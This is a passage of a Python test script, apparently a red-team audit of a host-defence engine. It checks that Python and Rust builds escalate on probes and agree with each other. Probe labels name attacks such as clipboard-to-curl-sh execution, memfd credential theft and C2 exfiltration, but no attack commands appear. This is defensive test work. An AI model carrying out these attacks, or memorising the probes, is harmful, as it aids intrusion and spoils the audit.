                    fails.append(f"RC-35 ({lang}): {key} inherited stale lineage: {t[key]}")
            for key in ("c3_recycled_malware_no_esys_r3", "c5_cold_tier_bare_pid_no_esys_r3"):
                if t[key]["response_level"] < 3 or t[key]["rule_id"] == "mesh.esys_advisory_only":
                    fails.append(f"RC-35 ({lang}): {key} inherited E_sys immunity: {t[key]}")

    elif pid == "L5E_03_RC36_LIVE_WARMED_PIPELINE_IS_SCORING_PRIMARY_CARD_AND_SERVICE_RS":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            for key in ("imds_fusion_major_r3", "memfd_persist_r3", "fw_shadow_plus_major_r3"):
                if t[key]["response_level"] < 3:
                    fails.append(f"RC-36 ({lang}): {key} missed R3: {t[key]}")
            if not t["imds_suspicion_fastpath"]["skipped_fastpath"]:
                fails.append(f"RC-36 ({lang}): suspicion fastpath not skipped: {t['imds_suspicion_fastpath']}")
        ex_py = py_out["extra"]
        if not (ex_py.get("service_rs_uses_is_scoring_primary_card") and ex_py.get("service_rs_skips_redundant_major")):
            fails.append(f"RC-36 live service.rs guard missing: {ex_py}")
        ex_rs = rs_out["extra"]
        if (
            "fusion.suspicion" not in ex_rs.get("rc36_warmed_imds_cards", [])
            or "fusion.major" not in ex_rs.get("rc36_warmed_imds_cards", [])
            or int(ex_rs.get("rc36_warmed_imds_level", 0)) < 3
            or "kernel" not in ex_rs.get("rc36_warmed_imds_planes", [])
            or "network" not in ex_rs.get("rc36_warmed_imds_planes", [])
        ):
            fails.append(f"RC-36 (rust live warmed Pipeline IMDS): failed R3 escalation: {ex_rs}")
        if (
            int(ex_rs.get("rc36_memfd_frame1_ingested_count", 0)) != 1
            or ex_rs.get("rc36_memfd_frame1_planes") != ["memory"]
            or int(ex_rs.get("rc36_memfd_persist_level", 0)) < 3
            or "memory" not in ex_rs.get("rc36_memfd_persist_planes", [])
        ):
            fails.append(f"RC-36 (rust live MemfdExec+Persist): failed redundant-major skip or R3: {ex_rs}")
        if (
            ex_rs.get("rc36_shadow_has_primary") is not False
            or ex_rs.get("rc36_shadow_ingested_major") is not True
            or int(ex_rs.get("rc36_shadow_final_level", 0)) < 3
            or ex_rs.get("is_scoring_suspicion") is not False
            or ex_rs.get("is_scoring_fw_shadow") is not False
            or ex_rs.get("is_scoring_fusion_major") is not False
            or ex_rs.get("is_scoring_mem_exec") is not True
            or ex_rs.get("is_scoring_fw_feed") is not True
        ):
            fails.append(f"RC-36 (rust fw.shadow + is_scoring_primary_card): predicate failed: {ex_rs}")

    elif pid in (
        "L5E_04_UNSEEN_STRICT_BENIGN_WAYLAND_PIPEWIRE_OBSIDIAN_VSCODE_GIT_SSH",
        "L5E_05_UNSEEN_STRICT_BENIGN_STEAM_PROTON_FLATPAK_BORG_JOURNALD",
    ):
        for lang, out in (("python", py_out), ("rust", rs_out)):
            if int(out["max_level"]) >= 3:
                fails.append(f"Strict benign workflow disrupted ({lang}): max_level=R{out['max_level']}")

    elif pid == "L5E_06_UNSEEN_NOVEL_AI_APT_A_CLIPBOARD_CURL_SH_MEMFD_CRED_RFC5737_C2":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            if "cue.wall_watch_ioc" not in t["s1_clipboard_lure_cue"]["cues"]:
                fails.append(f"APT A ({lang}): missing early cue.wall_watch_ioc: {t['s1_clipboard_lure_cue']}")
            if "cue.mem_inspect" not in t["s2_curl_sh_exec_cue"]["cues"]:
                fails.append(f"APT A ({lang}): missing early cue.mem_inspect: {t['s2_curl_sh_exec_cue']}")
            if t["s3_memfd_cred_r3"]["response_level"] < 3:
                fails.append(f"APT A ({lang}): Stage 3 memfd missed >= R3: {t['s3_memfd_cred_r3']}")
            if t["s4_rfc5737_c2_r4"]["response_level"] < 4:
                fails.append(f"APT A ({lang}): Stage 4 RFC 5737 C2 missed R4: {t['s4_rfc5737_c2_r4']}")

    elif pid == "L5E_07_UNSEEN_NOVEL_AI_APT_B_INBOUND_RCE_18H_STAGED_INODE_CANARY_EXFIL":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            if (
                t["s4_18h_cross_pid_handoff_r3"]["response_level"] < 2
                or "static" not in t["s4_18h_cross_pid_handoff_r3"]["active_planes"]
                or "kernel" not in t["s4_18h_cross_pid_handoff_r3"]["active_planes"]
            ):
                fails.append(f"APT B ({lang}): 18h cross-PID staged inode handoff failed transfer: {t['s4_18h_cross_pid_handoff_r3']}")
            if t["s5_canary_touch"]["response_level"] < 4:
                fails.append(f"APT B ({lang}): Deception canary touch missed R4: {t['s5_canary_touch']}")
            if (
                t["s6_exfil_r4"]["response_level"] < 4
                or len(t["s6_exfil_r4"]["active_planes"]) < 4
            ):
                fails.append(f"APT B ({lang}): Deception canary + exfil missed 4-plane R4: {t['s6_exfil_r4']}")

    elif pid == "L5E_08_UNSEEN_BATTERY_AC_VOI_STORM_STEADY_21MIN_RESERVE_AND_L2_SRAM":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            if "cue.wall_egress_hold" not in t["batt_reserve_floor_crisis_hold"]["cues"]:
                fails.append(f"VoI ({lang}): Battery crisis reserve floor failed initial WallEgressHold")
            if "cue.wall_egress_hold" not in t["post_toggle_reserve_crisis_hold"]["cues"]:
                fails.append(f"VoI ({lang}): Post-AC-toggle Battery crisis reserve floor failed WallEgressHold")
            w1 = int(t["ss_win1_end"]["wakes_so_far"]) - int(t["ss_win1_start"]["wakes_so_far"])
            w2 = int(t["ss_win2_end"]["wakes_so_far"]) - int(t["ss_win1_end"]["wakes_so_far"])
            if w1 > 21 or w2 > 21:
                fails.append(f"VoI ({lang}): Battery steady-state wakes exceeded 21/min ceiling: win1={w1}, win2={w2}")
        mem_b = int(rs_out.get("fixed_memory_bytes", 0))
        if mem_b <= 0 or mem_b > 524_288:
            fails.append(f"Rust fixed_memory_bytes={mem_b} exceeds 512 KiB (524288 B)")

    elif pid == "L5E_09_UNSEEN_MODE_ROLLBACK_SHADOW_OFF_ADAPTIVE_STRICT_AND_PRIVACY":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            if t["m_adaptive_r3"]["response_level"] < 3:
                fails.append(f"Mode ({lang}): Adaptive baseline missed R3: {t['m_adaptive_r3']}")
            if t["m_shadow_capped_r2"]["response_level"] > 2 or t["m_shadow_capped_r2"]["rule_id"] != "mesh.shadow_advisory":
                fails.append(f"Mode ({lang}): Shadow mode emitted enforcement > R2: {t['m_shadow_capped_r2']}")
            if t["m_shadow_integrity_capped_r2"]["response_level"] > 2 or t["m_shadow_integrity_capped_r2"]["rule_id"] != "mesh.shadow_advisory":
                fails.append(f"Mode ({lang}): Shadow mode emitted enforcement on R5 Integrity: {t['m_shadow_integrity_capped_r2']}")
            if t["m_off_noop_r0"]["response_level"] != 0 or not t["m_off_noop_r0"]["skipped_fastpath"] or t["m_off_noop_r0"]["cues"]:
                fails.append(f"Mode ({lang}): Off mode emitted verdict or cue: {t['m_off_noop_r0']}")
            if "intent" in t["m_strict_clip_cleared_no_intent"]["active_planes"]:
                fails.append(f"Mode ({lang}): Shadow/Off failed to clear clipboard_bridge: {t['m_strict_clip_cleared_no_intent']}")
            if t["m_strict_borderline_r3"]["response_level"] < 3:
                fails.append(f"Mode ({lang}): Strict borderline missed R3: {t['m_strict_borderline_r3']}")
            if t["m_adaptive_borderline_r2"]["response_level"] != 2:
                fails.append(f"Mode ({lang}): Adaptive borderline expected R2: {t['m_adaptive_borderline_r2']}")
            if t["m_adaptive_full_r4"]["response_level"] < 4:
                fails.append(f"Mode ({lang}): Adaptive rollback failed to restore R4: {t['m_adaptive_full_r4']}")
        ex_py = py_out["extra"]
        for k in (
            "redacted_rule_id_clamped",
            "redacted_level_clamped",
            "redacted_log_e_finite",
            "redacted_planes_filtered",
            "redacted_cues_filtered",
            "corr_in_adaptive",
            "corr_cleared_in_shadow",
            "corr_cleared_in_off",
            "all_mesh_rules_in_core_alerts",
        ):
            if not ex_py.get(k):
                fails.append(f"Privacy/Rollback check failed ({k}=False): {ex_py}")
        for lk in ("redacted_leaks", "snapshot_leaks", "live_redacted_leaks"):
            if ex_py.get(lk):
                fails.append(f"Privacy leak detected ({lk}): {ex_py[lk]}")

    elif pid == "L5E_10_UNSEEN_ADVERSARIAL_FUZZ_EXEC_CHURN_CAUSE_MOVES_EXTREME_PARITY":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            if t["fuzz_rejected_cross_plane_noop"]["response_level"] < 4 or "memory" not in t["fuzz_rejected_cross_plane_noop"]["active_planes"]:
                fails.append(f"Fuzz ({lang}): rejected cross-plane move corrupted Memory: {t['fuzz_rejected_cross_plane_noop']}")
            if "memory" not in t["fuzz_kernel_downgrade_blocked"]["active_planes"]:
                fails.append(f"Fuzz ({lang}): Kernel downgrade erased Memory: {t['fuzz_kernel_downgrade_blocked']}")
            if "deception" not in t["fuzz_accepted_cross_plane_move"]["active_planes"]:
                fails.append(f"Fuzz ({lang}): accepted cross-plane move to Deception failed: {t['fuzz_accepted_cross_plane_move']}")
            if t["fuzz_echo_rejected"]["rule_id"] != "mesh.echo_rejected":
                fails.append(f"Fuzz ({lang}): anti-echo gate failed: {t['fuzz_echo_rejected']}")
            if t["fuzz_u64_max_canary"]["response_level"] < 3:
                fails.append(f"Fuzz ({lang}): u64::MAX canary failed R3: {t['fuzz_u64_max_canary']}")
            if t["fuzz_pid1_esys_r2"]["response_level"] != 2 or t["fuzz_pid1_esys_r2"]["rule_id"] != "mesh.esys_advisory_only":
                fails.append(f"Fuzz ({lang}): PID 1 lost E_sys protection: {t['fuzz_pid1_esys_r2']}")
            if not math.isfinite(float(out["final_log_e"])):
                fails.append(f"Fuzz ({lang}): non-finite final_log_e")

    return len(fails) == 0, fails


def main() -> int:
    probes = build_probes()
    disjoint = verify_sha256_disjointness(probes)
    rs_results = run_rust_driver(probes)

    probe_records: list[dict[str, Any]] = []
    passed_count = 0
    failed_count = 0
    parity_pass_count = 0
    parity_fail_count = 0

    for pr in probes:
        pid = pr["probe_id"]
        py_out = _run_python_steps(pr)
        rs_out = rs_results[pid]
        parity_ok, parity_diffs = check_parity(py_out, rs_out)
        sec_ok, sec_fails = evaluate_security(pr, py_out, rs_out, parity_ok, parity_diffs)
        if sec_ok:
            passed_count += 1
        else:
            failed_count += 1
        if parity_ok:
            parity_pass_count += 1
        else:
            parity_fail_count += 1

        probe_records.append({
            "probe_id": pid,
            "category": pr["category"],
            "root_causes": pr["root_causes"],
            "summary": pr["summary"],
            "sha256_digest": disjoint["probe_digests"][pid],
            "security_passed": sec_ok,
            "parity_match": parity_ok,
            "parity_diffs": parity_diffs,
            "failure_details": sec_fails,
            "python_outcome": py_out,
            "rust_outcome": rs_out,
        })

    verdict = "REJECT" if failed_count > 0 or parity_fail_count > 0 else "ACCEPT"
    report = {
        "audit": "HearthMesh v1 (H13 / 7ff2b2f) Law 5e Independent Read-Only Red-Team Final Sign-Off Audit (Round 6)",
        "verdict": verdict,
        "total_probes": len(probes),
        "security_passed": passed_count,
        "security_failed": failed_count,
        "parity_matched": parity_pass_count,
        "parity_diverged": parity_fail_count,
        "rust_fixed_memory_bytes": rs_results[probes[0]["probe_id"]]["fixed_memory_bytes"],
        "sha256_disjointness": {
            "prior_corpus_count": disjoint["prior_corpus_count"],
            "prior_law4_count": disjoint["prior_law4_count"],
            "prior_law5_count": disjoint["prior_law5_count"],
            "prior_law5b_count": disjoint["prior_law5b_count"],
            "prior_law5c_count": disjoint["prior_law5c_count"],
            "prior_law5d_count": disjoint["prior_law5d_count"],
            "prior_digest_count": disjoint["prior_digest_count"],
            "probe_count": disjoint["probe_count"],
            "unique_probe_digests": disjoint["unique_probe_digests"],
            "cumulative_redteam_probes": disjoint["cumulative_redteam_probes"],
            "overlap_count": disjoint["overlap_count"],
        },
        "probes": probe_records,
    }
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    RESULTS_PATH.write_text(json.dumps(report, indent=2, sort_keys=False) + "\n", encoding="utf-8")

    print(f"=== Law 5e Red-Team Final Sign-Off Audit (Round 6, H13 / 7ff2b2f) Verdict: {verdict} ===")
    print(f"Probes: {len(probes)} | Defense Held: {passed_count} | Broken (Red-Team Wins): {failed_count}")
    print(f"Rust<->Python Parity: matched={parity_pass_count}, diverged={parity_fail_count}")
    print(f"Rust fixed_memory_bytes: {report['rust_fixed_memory_bytes']} B ({report['rust_fixed_memory_bytes'] / 1024.0:.2f} KiB <= 512 KiB)")
    print(
        f"SHA-256 Disjointness: prior={disjoint['prior_digest_count']} "
        f"(corpus={disjoint['prior_corpus_count']} + law4={disjoint['prior_law4_count']} "
        f"+ law5={disjoint['prior_law5_count']} + law5b={disjoint['prior_law5b_count']} "
        f"+ law5c={disjoint['prior_law5c_count']} + law5d={disjoint['prior_law5d_count']}), "
        f"new={disjoint['unique_probe_digests']}, overlap={disjoint['overlap_count']}, "
        f"cumulative_redteam={disjoint['cumulative_redteam_probes']}"
    )
    print()
    for rec in probe_records:
        status = "PASS" if rec["security_passed"] else "FAIL"
        par = "EQ" if rec["parity_match"] else "DIFF"
        print(
            f"[{status}] [{par:4s}] {rec['probe_id']:76s} "
            f"py=R{rec['python_outcome']['max_level']} rs=R{rec['rust_outcome']['max_level']} "
            f"cues(py/rs)={rec['python_outcome']['cues_emitted']}/{rec['rust_outcome']['cues_emitted']} "
            f"wakes(py/rs)={rec['python_outcome']['coalesced_wake_bursts']}/{rec['rust_outcome']['coalesced_wake_bursts']}"
        )
        for fd in rec["failure_details"]:
            print(f"    -> {fd}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
